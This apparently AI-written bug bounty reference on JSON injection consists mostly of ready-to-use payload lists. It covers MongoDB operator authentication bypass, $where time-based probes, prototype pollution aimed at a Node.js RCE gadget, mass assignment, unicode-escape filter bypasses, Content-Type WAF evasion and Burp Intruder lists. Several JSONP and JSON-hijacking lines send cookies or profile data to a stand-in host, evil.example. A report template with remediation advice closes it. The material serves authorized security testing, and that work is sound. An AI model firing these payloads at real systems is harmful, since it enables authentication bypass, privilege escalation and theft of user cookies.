Here is the **JSON Injection payload, test-case, and bug-bounty reference** in English, using the same grouped plain-text format as the previous lists. Replace `TARGET`, `evil.example`, `COLLABORATOR_DOMAIN`, and `ATTACKER` with your own values.

**Core rule before testing:** JSON injection is not one vulnerability — it is a family of parser-level, type-level, and authorization-level flaws that all travel through a JSON body. The finding is only real when the injected JSON **changes server state, bypasses an authorization check, reaches a dangerous sink, or is evaluated as code**. A 200 response with a reflected key is not a finding; you must demonstrate the **effect** on a protected resource or a second account. Also note that **Content-Type is part of the attack surface**: many backends parse JSON regardless of the declared type, and some WAFs skip body inspection for `application/json`.


## 1. Basic Detection and Type Confusion — Baseline Probes

These payloads confirm that the endpoint parses JSON and that the parser accepts unexpected types. Type confusion is the foundation of both NoSQL operator injection and authentication bypass.

**Basic type probes on a login-like endpoint:**

```json
{"login": "admin", "password": "admin"}
{"login": "", "password": ""}
{"login": null, "password": null}
{"login": 123, "password": 456}
{"login": true, "password": false}
{"login": ["admin"], "password": ["password"]}
{"login": {"username": "admin"}, "password": {"password": "password"}}
{"login": "@dm!n", "password": "p@ssw0rd#"}
{"login": "ad\\nmin", "password": "pa\\ssword"}
{"login": " ", "password": " "}
{"login": "a"*10000, "password": "b"*10000}
{"login": true, "password": true}
{"login": 1e+30, "password": 1e+30}
{"login": -1e+30, "password": -1e+30}
```

Source: Az0x7 JSON Attack checklist — 97 tests for authentication endpoints, covering empty values, nulls, numbers, booleans, arrays, nested objects, whitespace, and overlong values.

**What to look for:** a `500` or a different response when the type changes — for example, an array where a string is expected, or a boolean where a number is expected. A parser that coerces types may also treat `true` as `1` and `false` as `0`, which can bypass equality checks.


## 2. NoSQL Operator Injection — The Highest-Yield JSON Injection Class

When the application passes JSON values directly into a NoSQL query (MongoDB, CouchDB), replacing an expected string with a **query operator object** changes the query logic. This is the most common JSON injection finding in modern bug bounty.

**MongoDB operator payloads:**

```json
{"username": "admin", "password": {"$ne": null}}
{"username": "admin", "password": {"$gt": ""}}
{"username": "admin", "password": {"$exists": true}}
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": "admin", "password": {"$regex": "^.*$"}}
{"username": "admin", "password": {"$regex": "^a"}}
{"username": {"$in": ["admin", "administrator"]}, "password": {"$ne": null}}
{"username": "admin", "password": {"$ne": null, "$gt": ""}}
```

**$where JavaScript injection (MongoDB):**

```json
{"username": "admin", "password": {"$where": "sleep(5000)"}}
{"username": "admin", "password": {"$where": "this.password.match(/^a/)"}}
{"$where": "Object.keys(this)[0].match('^.{§§}§§.*')"}
```

The `$where` probe is the standard **blind NoSQL injection** technique. PortSwigger’s lab uses `$where` with `Object.keys(this)[index].match(...)` to enumerate unknown fields character-by-character.

**$where time-based confirmation:**

```json
{"username": "admin", "password": {"$where": "sleep(5000) || true"}}
```

A 5-second delay confirms JavaScript execution in the query.

**Bracket-notation equivalents (for query strings and form bodies, not JSON):**

```text
param[$ne]=x
param[$gt]=
param[$exists]=true
param[$regex]=.*
```

Source: WSTG NoSQL Injection — operator injection section, explicitly noting that JSON APIs accept operator objects directly and that `$ne`, `$gt`, `$exists` are the standard probes; Invicti NoSQL cheat sheet — `$ne`, `$gt`, `$where`, `$regex` as the core operator set; PortSwigger NoSQL operator injection lab for the `$where` enumeration technique.


## 3. Prototype Pollution — `__proto__` Injection Through JSON

In Node.js/JavaScript applications, a recursive merge, clone, or `Object.assign` that processes attacker-controlled JSON keys can write to `Object.prototype`. Every object in the runtime then inherits the planted property.

**Basic `__proto__` payloads:**

```json
{"__proto__": {"isAdmin": true}}
{"__proto__": {"role": "admin"}}
{"__proto__": {"verified": true}}
{"constructor": {"prototype": {"isAdmin": true}}}
{"prototype": {"isAdmin": true}}
```

**Nested / merge-targeted payloads:**

```json
{"__proto__": {"polluted": "yes"}}
{"__proto__": {"toString": "evil"}}
{"a": {"__proto__": {"admin": true}}}
```

**Prototype pollution via JSON merge — lodash / Object.assign context:**

```json
{"__proto__": {"shell": "/bin/sh", "NODE_OPTIONS": "--require /proc/self/environ"}}
```

This payload targets the Node.js `child_process` gadget: polluting `shell` and `NODE_OPTIONS` can lead to RCE when a child process is spawned.

**Prototype pollution via `js-cookie`-style attribute injection:**

```json
{"__proto__": {"domain": "evil.example", "secure": "false", "samesite": "None"}}
```

Source: WSTG Prototype Pollution — recursive merge, clone, and path-based assignment through `__proto__`, `constructor`, `prototype`; redcat HUNT-API-MISCONFIG — `__proto__` injection in JSON merge / `Object.assign` / `lodash _.merge`, polluted prototype reaching a sink; CVE-2026-46625 js-cookie `__proto__` attribute injection payload.

**Confirmation gate:** a polluted key echoed on a later request is only a **confirmed pollution primitive** (Low/Medium). Critical requires reaching a **sink** — an auth check reading the polluted property (privesc) or a Node gadget (RCE). State which one you demonstrated.


## 4. Mass Assignment — Extra JSON Fields That Change Server State

Related to prototype pollution but distinct: the application binds the entire JSON object into a model or ORM row without a per-field allowlist. You add fields the client is not supposed to control.

**Privilege escalation payloads:**

```json
{"is_admin": true, "role": "admin", "verified": true}
{"isAdmin": true, "role": "admin"}
{"admin": true, "email": "attacker@evil.example"}
{"verified": true, "email_verified": true}
```

**Server-managed fields:**

```json
{
  "name": "Injected User",
  "email": "injected@example.com",
  "credential": "StrongPassword123!",
  "createdBy": "<attacker-uuid>",
  "updatedBy": "<attacker-uuid>",
  "createdDate": "1999-12-27T13:10:47.666Z"
}
```

This payload injects server-managed audit fields into a registration request — a Fluid Attacks finding against a real registration endpoint.

**Mass assignment through nested objects:**

```json
{"profile": {"isAdmin": true, "role": "admin"}}
{"user": {"verified": true, "plan": "enterprise"}}
```

**Confirmation gate:** sending `{"isAdmin": true}` and getting a 200 is **not proof** — the binder may have silently dropped the field. Re-read the object (`GET` after `PATCH`) and confirm the privileged field actually flipped, then confirm the new privilege is **enforced** (you can now reach an admin-only route).


## 5. Parser Differentials and Unicode Escape Bypass

When one component inspects **raw JSON text** and another **decodes it**, a `\uXXXX` escape for a key or value creates a parser differential. The literal string `"payout_address"` may be blocked while `"\u0070ayout_address"` passes the raw-text check and decodes to the same key downstream.

**Unicode-escaped key payloads:**

```json
{"\u0070ayout_address": "0xATTACKER"}
{"\u0069s_admin": true}
{"\u0072ole": "admin"}
{"\u0061dmin": true}
```

**Unicode-escaped value payloads:**

```json
{"username": "\u0061\u0064\u006d\u0069\u006e"}
{"password": "\u0070\u0061\u0073\u0073\u0077\u006F\u0072\u0064"}
{"role": "\u0061\u0064\u006d\u0069\u006e"}
```

Source: swarmmemo bug bounty case — `\u0070ayout_address` bypassed a raw `strings.Contains(c.Data, "payout_address")` check while downstream JSON consumers decoded it to `payout_address`, bypassing a 24-hour device hold and poisoning the USDC payout address; Az0x7 checklist — Unicode escape sequences in credentials; WSTG JSON parser differential — escaped keys (`"\u0072ole"` vs `"role"`) and unpaired surrogates (`\ud800`).

**Other parser-differential probes:**

```json
{"a": 1, "a": 2}
{"\u0061": 1, "a": 2}
{"a": 1, "A": 2}
```

Duplicate keys are the classic differential: one parser keeps the first, another keeps the last, and a third rejects the document. If the security check sees the first value and the business logic uses the second, you have an injection primitive.


## 6. Malformed JSON and Structural Manipulation

These payloads test whether the parser is strict, whether errors leak stack traces, and whether structural breaks allow injecting a **second JSON document**.

**Malformed / boundary payloads:**

```json
{"login": "admin", "password": "admin"
{"login": "admin", "password": "admin", }
{"login": "admin"}
{"password": "admin"}
{"login" "admin", "password": "password"}
{"": "", "": ""}
{"login":, "password":}
```

Source: Az0x7 checklist — missing brace, extra comma, missing key, missing colon, empty keys.

**Trailing garbage / parser confusion:**

```json
{"login": "admin", "password": "password"}@@@@@@
{"login": "admin", "password": "password"}{"extra": 1}
```

The first payload tests whether the parser ignores trailing data; the second tests whether it accepts **concatenated JSON objects** — a classic request-smuggling-adjacent primitive.

**Control characters and whitespace inside strings:**

```json
{"login": "ad\u0000min", "password": "pass\u0000word"}
{"login": "ad\nmin", "password": "pa\nssword"}
{"login": "ad\tmin", "password": "pa\tssword"}
```

Null bytes inside strings can truncate downstream C-based handlers; newline/tab inside strings can break regex-based filters.

**Literal 0x1A trailing-data bypass (json-smart CVE-2026-113602 lineage):**

```text
{"a":1}<0x1A>malformed
```

`json-smart` through 2.6.0 allowed a literal `0x1A` character to bypass strict-mode trailing-data checks, creating a parser differential with downstream Jackson/Gson parsers. If the target uses a Java JSON stack, test whether a `0x1A` byte after the valid document is accepted by the validation layer but rejected or reinterpreted by the business parser.


## 7. Content-Type Bypass — Relabeling to Skip Inspection

When the backend parses JSON regardless of the declared Content-Type, relabeling the request can bypass WAF body inspection. Some WAFs **exempt `application/json` from body scanning** entirely.

**Content-Type manipulation payloads:**

```text
Content-Type: application/json
Content-Type: application/json;charset=utf-8
Content-Type: text/plain
Content-Type: application/x-www-form-urlencoded
Content-Type: multipart/form-data
Content-Type: application/json<tab>garbage
Content-Type: <U+00A0>application/json
```

Source: CVE-2026-136241 — setting Content-Type to `application/json`, `multipart/form-data`, or other exempted types skips WAF body scanning entirely, letting the payload pass byte-for-byte; CVE-2026-142240 (OWASP Coraza) — leading Unicode whitespace (U+00A0) in Content-Type defeats JSON/XML body inspection rules; CVE-2026-3419 / Fastify — RFC-invalid Content-Type headers bypass validity checks and reach the parser; Fastify tab-character bypass — a tab followed by arbitrary content bypasses body validation while the server still parses as the original type.


## 8. JSON Hijacking and Client-Side JSON Injection

When a JSON response is evaluated as JavaScript rather than parsed as data, or when a JSONP callback is attacker-controlled, you have a client-side JSON injection.

**Classic JSON hijacking (array constructor / `__defineSetter__`):**

```javascript
<script>
Object.prototype.__defineSetter__('email', function(obj) {
  document.location = 'https://evil.example/?e=' + obj;
});
</script>
<script src="https://TARGET/api/user/profile.json"></script>
```

This only works on **older browsers** where a JSON array/object literal could be loaded as a script and setters fired. Modern browsers no longer execute top-level JSON as script, so this class is largely historical — test it only against legacy targets.

**JSONP callback injection:**

```text
https://TARGET/api/data?callback=alert(1)
https://TARGET/api/data?callback=function(){fetch('https://evil.example/?c='+document.cookie)}
```

**Client-side eval of JSON:**

```javascript
eval('(' + attackerControlledJson + ')')
```

If the application evaluates a JSON string directly instead of parsing it, anything in the JSON executes immediately — no `<script>` tag is needed.

**Remote config merge → XSS (Inspectiv-style):**

```json
{"scripts": [{"url": "https://evil.example/x.js"}], "otherKey": "override"}
```

A chat widget fetched attacker-controlled JSON, merged it with `lodash.merge` where **attacker keys win on collision**, and injected every `scripts[]` entry as a `<script src>` with no allow-list and no SRI. If an endpoint merges JSON into a config object and the config has a script-injection sink, this is the payload shape.


## 9. Real Bug Bounty and CVE-Derived Payloads

**USDC payout diversion via Unicode-escaped JSON key (private bounty, 2026):** `{"\u0070ayout_address": "0xATTACKER"}` bypassed a raw-string `payout_address` check and redirected USDC payouts to the attacker wallet.

**Inspectiv remote-config JSON merge → universal reflected XSS (private program, 2026):** attacker-controlled JSON fetched from a `?config=` URL was merged with `lodash.merge` and any `scripts[]` entry became a `<script src>` — code execution on every domain shipping the widget.

**Fortinet FortiManager/FortiAnalyzer JRPC JSON injection (CVE-2026-126170):** a valid JSON request to `/jsonrpc` placed `$(id)` in the `server` field of the internal `/sys/api/smtptest` operation, carrying shell injection inside valid JSON rather than breaking JSON syntax.

**Flowise mass assignment via nested JSON (Fluid Attacks):** registration request injected `createdBy`, `updatedBy`, `createdDate` server-managed fields into the JSON body.

**Kysely MySQL JSON path SQL injection (GHSA-fr9j-6mvq-frcv):** user input passed to `.key()` / JSON path builder methods compiled to `'$.\'' OR 1=1 --'`, turning a JSON path parameter into SQL injection.

**CVE-2026-113602 (json-smart):** literal `0x1A` character bypassed strict-mode trailing-data checks, creating parser differentials with Jackson/Gson.


## 10. Burp Intruder Payload List — Direct Load

Load these lines into Intruder’s **Simple list** (or use Burp’s **JSON payload type** for structured fuzzing). Use `Grep - Match` rules: `admin`, `isAdmin`, `"role"`, `500`, `SQL`, `undefined`, `COLLABORATOR`.

**Type and structure probes:**

```json
{"login": null, "password": null}
{"login": 123, "password": 456}
{"login": true, "password": false}
{"login": ["admin"], "password": ["password"]}
{"login": {"$ne": null}, "password": {"$ne": null}}
{"login": true, "password": true}
{"login": 1e+30, "password": 1e+30}
{"login": "ad\\nmin", "password": "pa\\ssword"}
{"login": "ad\u0000min", "password": "pass\u0000word"}
{"login": "admin", "password": "admin", }
{"login": "admin", "password": "admin"
{"login": "admin", "password": "password"}@@@@@@
{"login": "admin", "password": "password"}{"extra": 1}
{"login": "admin", "login": "user", "password": "password"}
{"login": "admin", "password": "admin", "extra": "extra"}
{"": "admin", "password": "password"}
```

**NoSQL operator probes:**

```json
{"username": "admin", "password": {"$ne": null}}
{"username": "admin", "password": {"$gt": ""}}
{"username": "admin", "password": {"$exists": true}}
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": "admin", "password": {"$regex": "^.*$"}}
{"username": "admin", "password": {"$where": "sleep(5000)"}}
```

**Prototype pollution probes:**

```json
{"__proto__": {"isAdmin": true}}
{"__proto__": {"role": "admin"}}
{"constructor": {"prototype": {"isAdmin": true}}}
{"a": {"__proto__": {"admin": true}}}
```

**Mass assignment probes:**

```json
{"is_admin": true, "role": "admin", "verified": true}
{"isAdmin": true}
{"verified": true}
{"createdBy": "<uuid>", "updatedBy": "<uuid>"}
```

**Unicode escape probes:**

```json
{"\u0069s_admin": true}
{"\u0072ole": "admin"}
{"username": "\u0061\u0064\u006d\u0069\u006e"}
{"\u0070ayout_address": "0xATTACKER"}
```

**Intruder strategy:** first send the type probes and look for `500` or a response-length change — that confirms the parser accepts unexpected types. If a NoSQL stack is present, switch to the operator block and confirm with a `$where` time delay. For authorization findings, switch to the mass-assignment block and **re-read the object** to confirm the field actually persisted. For parser differentials, send the `\uXXXX` escaped version of a blocked key and compare the response to the literal version. **Do not cycle through all payloads blindly** — the first response difference tells you which injection class applies.


## 11. Final Report Template

**Title**
JSON Injection in `[endpoint]` leading to `[authentication bypass / privilege escalation / RCE / data exfiltration]`

**Severity**
`[Critical / High]` — authentication bypass and privilege escalation are High; RCE via prototype pollution or parser differential is Critical; reflected-key pollution without a sink is Low/Medium.

**Summary**
The endpoint at `[endpoint]` accepts a JSON body and passes attacker-controlled keys and values into `[NoSQL query / object merge / model binder / parser]` without type validation or key allowlisting. An attacker can inject operator objects, prototype-polluting keys, or server-managed fields to `[effect]`.

**Affected Asset**
- URL: `https://[target]/[path]`
- Input: `[JSON body / JSONP callback / remote config JSON]`
- Injection class: `[NoSQL operator / prototype pollution / mass assignment / parser differential / Unicode escape bypass / content-type bypass]`
- Confirmation channel: `[state change re-read / time delay / second-account privilege check / OOB callback]`

**Steps to Reproduce**
1. Send the baseline type probe (`{"login": null}`) and observe a `500` or response difference.
2. For NoSQL, send `{"username": "admin", "password": {"$ne": null}}` and confirm authentication bypass.
3. For prototype pollution, send `{"__proto__": {"isAdmin": true}}`, re-read a profile object, and confirm the inherited property appears.
4. For mass assignment, send `{"is_admin": true}`, re-read the object, and confirm the field persisted and the privilege is enforced.
5. For parser differential, send the `\uXXXX` escaped version of a blocked key and confirm the downstream parser decodes it while the filter misses it.

**Impact**
- Authentication bypass via NoSQL operator injection.
- Privilege escalation via mass assignment or prototype pollution.
- RCE via Node.js prototype-pollution gadgets.
- Payout/identity redirection via Unicode-escape parser differentials.
- Client-side code execution via JSON merged into a script-injection sink.

**Remediation**
- Validate JSON against a strict schema; reject unexpected types and unknown keys.
- For NoSQL, never pass raw JSON values into query objects — coerce to string/number and use parameterized query builders.
- Filter dangerous keys (`__proto__`, `constructor`, `prototype`) before any recursive merge, clone, or `Object.assign`.
- Use per-field allowlists for model binding; never bind the entire request body into an ORM row.
- Normalize and decode JSON **before** authorization checks; do not compare raw JSON text for security decisions.
- Do not exempt `application/json` from WAF body inspection without a documented rationale.
- Disable JSONP; do not `eval()` JSON — use `JSON.parse`.

**References**
- OWASP WSTG: NoSQL Injection, Prototype Pollution, JSON parser differentials.
- PortSwigger Web Security Academy: NoSQL operator injection labs.
- redcat HUNT-API-MISCONFIG skill (mass assignment, prototype pollution).
- Az0x7 JSON Attack checklist — 97 tests for authentication endpoints.
- CVE-2026-113602 (json-smart), CVE-2026-126170 (FortiManager), CVE-2026-46625 (js-cookie), CVE-2026-142240 (Coraza).


**Sources used for this reference**
WSTG NoSQL Injection and Prototype Pollution (operator objects, `__proto__` merge, parser differentials); Invicti NoSQL cheat sheet (`$ne`, `$gt`, `$where`, `$regex`); redcat HUNT-API-MISCONFIG (mass assignment, prototype pollution, confirmation gates); Az0x7 JSON Attack checklist (97 authentication-endpoint tests covering type confusion, malformed JSON, Unicode, control characters); Sploitus OffensiveQueries JSON injection examples; swarmmemo USDC payout case (`\u0070ayout_address` parser differential); Inspectiv remote-config JSON merge → XSS case; CVE-2026-113602 json-smart `0x1A` trailing-data bypass; CVE-2026-136241 and CVE-2026-142240 Content-Type inspection bypasses; CVE-2026-46625 js-cookie `__proto__` attribute injection; Fluid Attacks mass-assignment case; PortSwigger NoSQL operator injection lab (`$where` enumeration); WSTG JSON parser differential guidance.
